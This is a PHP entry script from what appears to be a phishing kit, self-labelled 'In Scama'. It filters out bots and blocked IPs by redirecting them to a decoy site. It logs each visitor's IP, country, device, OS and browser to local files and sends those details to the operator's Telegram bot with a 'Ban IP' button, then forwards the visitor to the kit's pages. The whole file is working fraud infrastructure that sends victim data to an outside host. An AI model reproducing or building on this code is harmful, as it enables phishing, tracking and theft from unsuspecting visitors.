<?php
	error_reporting(0);
    session_start();
    include "./antibots-debug/antibots.php";
	include "./libraries/geoplugin.class.php";
	include "./libraries/UserInfo.php";
	include "./setting/functions.php";
	
    function isBlocked($ip) {
        $blockedIPs = file_get_contents('./panel/actions/blocked_ips.txt');
        return strpos($blockedIPs, $ip) !== false;
    }

    $userIP = get_client_ip();

    if (isBlocked($userIP)) {
        header("Location: https://www.superhonda.com/");
        exit();
    }

	$geoplugin = new geoPlugin();
	$geoplugin->locate();
	$ip = get_client_ip();
    $present_time = date("H:i:s"."-"."m/d/y");

    if ($_SERVER['HTTP_HOST'] === "localhost") {
        $_SERVER['HTTP_HOST'] = "127.0.0.1";
    }

    $user_ip = get_client_ip() . $geoplugin->countryCode; 
    $id_user = rand(0, 1000000); 
    $current_page = "In Scama"; 
    $timestamp =  date("Y-m-d H:i:s");
    $user_agent =   " DEVICE = " .UserInfo::get_device()." SYSTEM TYPE = ". UserInfo::get_os(). " BROWSER VISIT = ". UserInfo::get_browser();
    $block_user = get_client_ip();
    $user_data = "$id_user,$current_page,$user_ip,$timestamp,$user_agent,$block_user\n";
    file_put_contents("./panel/get-panel/info-panel.txt", $user_data, FILE_APPEND);

    $currentUrl = "https://" . $_SERVER['HTTP_HOST'] . $_SERVER['REQUEST_URI'];
    $parsedUrl = parse_url($currentUrl);
    $path = isset($parsedUrl['path']) ? $parsedUrl['path'] : '';
    $segments = explode('/', trim($path, '/'));
    $firstFolder = !empty($segments[0]) ? $segments[0] : 'default_folder';
    $newLink = "https://" . $_SERVER['HTTP_HOST'] . "/$firstFolder/panel/actions/block_user.php?block_user=$ip&user_id=$id_user";

    // Save Data In Document Text :
    $text_to_result = "========= VISIT =========\r\n" . 
    "IP - ".get_client_ip()."\t\t | \t\t". 
    $geoplugin->countryCode ."\r\n". 
    " DEVICE = " .UserInfo::get_device()."\r\n".
    " SYSTEM TYPE = ". UserInfo::get_os()."\r\n". 
    " BROWSER VISIT = ". UserInfo::get_browser()."\r\n".
    "DATE AND TIME = ". $present_time ."\r\n";

    $file = fopen("./file/file.txt", "a");
    fwrite($file, $text_to_result. "\n");
    fclose($file);
    
    // Send Data To Telegram :
    $message = 
    "🛎========= VISIT =========🛎\r\n" . 
    "📍IP - ".get_client_ip()."\t\t | \t\t". 
    $geoplugin->countryCode ."\r\n". 
    "💻 DEVICE = " .UserInfo::get_device()."\r\n".
    "♻️ SYSTEM TYPE = ". UserInfo::get_os()."\r\n". 
    "🌐 BROWSER VISIT = ". UserInfo::get_browser()."\r\n".
    "DATE AND TIME = ". $present_time ."\r\n";

    $bot_url  = TOKEN;
    $chatid  = CHATID;
    $ban = $newLink;
    
    $keyboard = json_encode([
        "inline_keyboard" => [
            [
                [
                    "text" => "🛑 Ban IP 🛑",
                    "url" => "$ban"
                ]
    
            ]
        ]
    ]);

    $parameters = array(
        "chat_id" => $chatid,
        "text" => $message,
        'reply_markup' => $keyboard
    );

    $send = ($parameters);
    $website_telegram = "https://api.telegram.org/bot{$bot_url}";
    $ch = curl_init($website_telegram . '/sendMessage');
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, ($send));
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    $result = curl_exec($ch);
    curl_close($ch);

    echo 
    "<script>
        window.location = './pages/index.php';
    </script>";

exit;
?>